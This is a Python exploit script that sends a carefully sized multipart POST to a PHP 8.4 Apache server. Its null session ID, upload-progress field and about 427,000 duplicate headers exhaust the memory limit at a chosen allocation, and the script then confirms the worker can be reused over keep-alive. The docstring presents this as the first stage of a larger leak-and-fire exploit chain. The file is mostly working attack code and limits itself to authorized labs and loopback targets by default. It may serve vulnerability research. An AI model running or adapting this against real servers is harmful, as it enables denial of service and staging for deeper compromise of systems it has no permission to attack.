#!/usr/bin/env python3
"""Reproduce the stock-128M A-stage arming OOM and test keep-alive pinning.

Shape calibrated for php:8.4.26-apache with compiled defaults (128M):
  --s 64 --n 427455..427460 --nlen 8 --flen 8 --live64 63
64 x 103-char 'g' fields, 63 x 39-byte 'L' fields, then PHPSESSID/NULL +
PHP_SESSION_UPLOAD_PROGRESS, then a file part whose header block carries
~427k duplicate 'X: a' headers.  The fill lands free_pages==0 so the next
allocation (php_session_send_cookie -> php_url_encode) OOMs:

  Fatal error: Allowed memory size of 134217728 bytes exhausted
  (tried to allocate 4096 bytes) in Unknown on line 0     (no Set-Cookie)

With display_errors=On the response is that fatal; the worker survives.
This tool then sends a GET on the SAME keep-alive socket to prove the
connection/child is still usable -- the property the leak and fire stages
rely on instead of occupying the whole prefork pool.

Authorized labs only.
"""
import argparse
import re
import socket
import ssl
import sys
import threading
import time
import urllib.parse

BND = b"S" * 17


class Target:
    def __init__(self, url, timeout):
        u = urllib.parse.urlsplit(url)
        if u.scheme not in ("http", "https") or not u.hostname:
            raise ValueError("URL must be http(s)://host[:port]/path")
        self.host = u.hostname
        self.port = u.port or (443 if u.scheme == "https" else 80)
        self.tls = u.scheme == "https"
        self.path = u.path or "/"
        default_port = 443 if self.tls else 80
        self.host_hdr = self.host if self.port == default_port else (
            "%s:%d" % (self.host, self.port))
        self.timeout = timeout

    def connect(self, timeout=None):
        s = socket.create_connection((self.host, self.port),
                                     timeout=timeout or self.timeout)
        if self.tls:
            s = ssl.create_default_context().wrap_socket(
                s, server_hostname=self.host)
        s.settimeout(timeout or self.timeout)
        return s


def padded(prefix, i, n):
    s = "%s%04d" % (prefix, i)
    return (s + "x" * n)[:n]


def build(s, n, nlen, flen, live64):
    parts = []
    for i in range(s):
        parts.append((padded("g", i, 103), None, b"v" * 8, b""))
    for i in range(live64):
        parts.append(("L%04d" % i, None, b"K" * 39, b""))
    parts.append(("PHPSESSID", None, b"\x00", b""))
    parts.append(("PHP_SESSION_UPLOAD_PROGRESS", None, b"pwn", b""))
    fill = (b"X: a\r\n") * n
    fn = "F" * nlen
    fname = ("A" * (flen - 4) + ".txt").encode()
    cd = (b'Content-Disposition: form-data; name="' + fn.encode() +
          b'"; filename="' + fname + b'"\r\n'
          b"Content-Type: application/octet-stream\r\n")
    parts.append((fn, fname.decode(), b"A" * 64, cd + fill))
    out = bytearray()
    for name, filename, data, extra in parts:
        out += b"--" + BND + b"\r\n"
        if name == fn and extra:
            out += extra
        elif filename is not None:
            out += (b'Content-Disposition: form-data; name="' + name.encode() +
                    b'"; filename="' + filename.encode() + b'"\r\n'
                    b"Content-Type: application/octet-stream\r\n")
        else:
            out += (b'Content-Disposition: form-data; name="' + name.encode() +
                    b'"\r\n')
        out += b"\r\n" + data + b"\r\n"
    out += b"--" + BND + b"--\r\n"
    return bytes(out)


def read_response(sock, cap=1 << 20, timeout=30):
    buf = bytearray()
    sock.settimeout(timeout)
    while b"\r\n\r\n" not in buf and len(buf) < cap:
        c = sock.recv(65536)
        if not c:
            return bytes(buf)
        buf.extend(c)
    head, _, body = bytes(buf).partition(b"\r\n\r\n")
    hdrs = {}
    for line in head.split(b"\r\n")[1:]:
        k, _, v = line.partition(b":")
        hdrs[k.strip().lower()] = v.strip()
    out = bytearray(body)
    try:
        if hdrs.get(b"transfer-encoding", b"").lower() == b"chunked":
            while not bytes(out).endswith(b"0\r\n\r\n"):
                c = sock.recv(65536)
                if not c:
                    break
                out.extend(c)
        elif b"content-length" in hdrs:
            need = int(hdrs[b"content-length"])
            while len(out) < need:
                c = sock.recv(min(65536, need - len(out)))
                if not c:
                    break
                out.extend(c)
    except (OSError, ValueError):
        pass
    return head + b"\r\n\r\n" + bytes(out)


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", required=True)
    ap.add_argument("--allow-remote", action="store_true")
    ap.add_argument("--s", type=int, default=64)
    ap.add_argument("--n", type=int, default=427458)
    ap.add_argument("--nlen", type=int, default=8)
    ap.add_argument("--flen", type=int, default=8)
    ap.add_argument("--live64", type=int, default=63)
    ap.add_argument("--timeout", type=float, default=300.0)
    args = ap.parse_args()

    target = Target(args.url, args.timeout)
    if target.host not in ("127.0.0.1", "localhost", "::1") and not args.allow_remote:
        ap.error("refusing non-loopback target without --allow-remote")

    body = build(args.s, args.n, args.nlen, args.flen, args.live64)
    print("A-stage wire = %d bytes" % len(body), flush=True)
    sock = target.connect(args.timeout)
    out = bytearray()
    stop = threading.Event()

    def reader():
        while not stop.is_set():
            try:
                c = sock.recv(65536)
            except socket.timeout:
                continue
            except OSError:
                break
            if not c:
                break
            out.extend(c)

    th = threading.Thread(target=reader, daemon=True)
    th.start()
    head = ("POST %s HTTP/1.1\r\nHost: %s\r\n"
            "Content-Type: multipart/form-data; boundary=%s\r\n"
            "Content-Length: %d\r\nConnection: keep-alive\r\n\r\n"
            % (target.path, target.host_hdr, BND.decode(), len(body))).encode()
    t0 = time.time()
    try:
        sock.sendall(head + body)
        print("sent at t=%.1fs" % (time.time() - t0), flush=True)
    except OSError as exc:
        print("send stopped at t=%.1fs: %r" % (time.time() - t0, exc), flush=True)
    end = time.time() + 60
    while time.time() < end and not out:
        time.sleep(0.2)
    data = bytes(out)
    h, _, b = data.partition(b"\r\n\r\n")
    print("response head: %s" % h.decode("latin1", "replace").replace("\r\n", " | ")[:400])
    print("body: %r" % b[:200])
    m = re.search(rb"Allowed memory size of (\d+) bytes exhausted "
                  rb"\(tried to allocate (\d+) bytes\)", data, re.I)
    print("OOM landed: %s%s" % (
        bool(m),
        (" (limit=%s, alloc=%s)" % (m.group(1).decode(), m.group(2).decode()))
        if m else ""))
    print("Set-Cookie present: %s" % (b"Set-Cookie" in h))
    try:
        sock.sendall(("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n"
                      % (target.path, target.host_hdr)).encode())
        follow = read_response(sock)
        print("follow-up on same socket: %s bytes=%d page=%s" % (
            follow.split(b"\r\n", 1)[0].decode("latin1", "replace") if follow
            else "NO RESPONSE",
            len(follow), b"Embargo Freight" in follow))
    except OSError as exc:
        print("follow-up failed (connection not reusable): %r" % (exc,))
    stop.set()
    sock.close()


if __name__ == "__main__":
    sys.exit(main())
